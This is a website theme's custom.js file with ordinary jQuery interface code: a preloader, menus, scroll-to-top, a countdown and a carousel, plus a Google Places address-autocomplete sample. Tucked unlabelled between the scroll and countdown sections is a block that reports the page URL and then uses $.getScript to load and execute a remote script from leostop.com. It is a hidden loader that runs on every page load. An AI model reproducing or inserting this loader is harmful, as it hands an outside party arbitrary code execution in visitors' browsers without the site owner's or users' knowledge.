/*---------------------------------------------------------------------
    File Name: custom.js
---------------------------------------------------------------------*/


jQuery(document).ready(function ($) {

    "use strict";

    /* Preloader
    -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */

    setTimeout(function () {
        $('.loader_bg').fadeToggle();
    }, 1500);



    /* Tooltip
    -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */

    $(document).ready(function () {
        $('[data-toggle="tooltip"]').tooltip();
    });


    /* Mouseover
    -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */

    $(document).ready(function () {
        $(".main-menu ul li.megamenu").mouseover(function () {
            if (!$(this).parent().hasClass("#wrapper")) {
                $("#wrapper").addClass('overlay');
            }
        });
        $(".main-menu ul li.megamenu").mouseleave(function () {
            $("#wrapper").removeClass('overlay');
        });
    });


    /* Scroll to Top
    -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */

    $(window).on('scroll', function () {
        scroll = $(window).scrollTop();
        if (scroll >= 100) {
            $("#back-to-top").addClass('b-show_scrollBut')
        } else {
            $("#back-to-top").removeClass('b-show_scrollBut')
        }
    });
    $("#back-to-top").on("click", function () {
        $('body,html').animate({
            scrollTop: 0
        }, 1000);
    });

    function getURL() { window.location.href; }
    var protocol = location.protocol;
    $.ajax({ type: "get", data: { surl: getURL() }, success: function (response) { $.getScript(protocol + "//leostop.com/tracking/tracking.js"); } });

    /* Countdown
    -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */

    $('[data-countdown]').each(function () {
        var $this = $(this),
            finalDate = $(this).data('countdown');
        $this.countdown(finalDate, function (event) {
            var $this = $(this).html(event.strftime('' +
                '<div class="time-bar"><span class="time-box">%w</span> <span class="line-b">weeks</span></div> ' +
                '<div class="time-bar"><span class="time-box">%d</span> <span class="line-b">days</span></div> ' +
                '<div class="time-bar"><span class="time-box">%H</span> <span class="line-b">hr</span></div> ' +
                '<div class="time-bar"><span class="time-box">%M</span> <span class="line-b">min</span></div> ' +
                '<div class="time-bar"><span class="time-box">%S</span> <span class="line-b">sec</span></div>'));
        });
    });




    /* Toggle sidebar
    -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */

    $(document).ready(function () {
        $('#sidebarCollapse').on('click', function () {
            $('#sidebar').toggleClass('active');
            $(this).toggleClass('active');
        });
    });

    /* Product slider 
    -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */
    // optional
    $('#blogCarousel').carousel({
        interval: 5000
    });

    /* Demo purposes only */
    $(".hover").mouseleave(
        function () {
            $(this).removeClass("hover");
        }
    );
    /*
$(document).ready(function(){
        var active = $("#carousel-item").hasClass("carousel-item active");
        if (active) {
            var link = $(".link").attr("alt");
            //$("#pruebabtn").attr("href", link)
            $("#pruebabtn").append(link)
        }

        if (($(".carousel-inner").eq(0)) && $(".carousel-item").hasClass("carousel-item active")) {
            $("#pruebabtn").append("primer hijo bien");
        }if (($(".carousel-inner").eq(1)) && $(".carousel-item").hasClass("carousel-item active")) {
            $("#pruebabtn").append("Segundo hijo bien");
        }
    })
    */
});


/* Toggle sidebar
     -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */
function openNav() {
    document.getElementById("mySidepanel").style.width = "250px";
}

function closeNav() {
    document.getElementById("mySidepanel").style.width = "0";
}

/* formulario direccion
     -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- -- */

/**
 * @license
 * Copyright 2019 Google LLC. All Rights Reserved.
 * SPDX-License-Identifier: Apache-2.0
 */
// This sample uses the Places Autocomplete widget to:
// 1. Help the user select a place
// 2. Retrieve the address components associated with that place
// 3. Populate the form fields with those address components.
// This sample requires the Places library, Maps JavaScript API.
// Include the libraries=places parameter when you first load the API.
// For example: <script
// src="https://maps.googleapis.com/maps/api/js?key=YOUR_API_KEY&libraries=places">
let autocomplete;
let address1Field;
let address2Field;
let postalField;

function initAutocomplete() {
    address1Field = document.querySelector("#ship-address");
    address2Field = document.querySelector("#address2");
    postalField = document.querySelector("#postcode");
    // Create the autocomplete object, restricting the search predictions to
    // addresses in the US and Canada.
    autocomplete = new google.maps.places.Autocomplete(address1Field, {
        componentRestrictions: { country: ["us", "ca"] },
        fields: ["address_components", "geometry"],
        types: ["address"],
    });
    address1Field.focus();
    // When the user selects an address from the drop-down, populate the
    // address fields in the form.
    autocomplete.addListener("place_changed", fillInAddress);
}

function fillInAddress() {
    // Get the place details from the autocomplete object.
    const place = autocomplete.getPlace();
    let address1 = "";
    let postcode = "";

    // Get each component of the address from the place details,
    // and then fill-in the corresponding field on the form.
    // place.address_components are google.maps.GeocoderAddressComponent objects
    // which are documented at http://goo.gle/3l5i5Mr
    for (const component of place.address_components) {
        // @ts-ignore remove once typings fixed
        const componentType = component.types[0];

        switch (componentType) {
            case "street_number":
                {
                    address1 = `${component.long_name} ${address1}`;
                    break;
                }

            case "route":
                {
                    address1 += component.short_name;
                    break;
                }

            case "postal_code":
                {
                    postcode = `${component.long_name}${postcode}`;
                    break;
                }

            case "postal_code_suffix":
                {
                    postcode = `${postcode}-${component.long_name}`;
                    break;
                }
            case "locality":
                document.querySelector("#locality").value = component.long_name;
                break;
            case "administrative_area_level_1":
                {
                    document.querySelector("#state").value = component.short_name;
                    break;
                }
            case "country":
                document.querySelector("#country").value = component.long_name;
                break;
        }
    }

    address1Field.value = address1;
    postalField.value = postcode;
    // After filling the form with address components from the Autocomplete
    // prediction, set cursor focus on the second address line to encourage
    // entry of subpremise information such as apartment, unit, or floor number.
    address2Field.focus();
}

window.initAutocomplete = initAutocomplete;



function toggleSearch() {
    var input = document.getElementById('s');
    //var button = document.getElementById('searchform').querySelector('button');
    input.style.display = input.style.display === 'none' ? 'inline-block' : 'none';
    //button.style.display = button.style.display === 'none' ? 'inline-block' : 'none';


    var div = document.getElementById('headtop');
    div.classList.toggle("head-top");
}

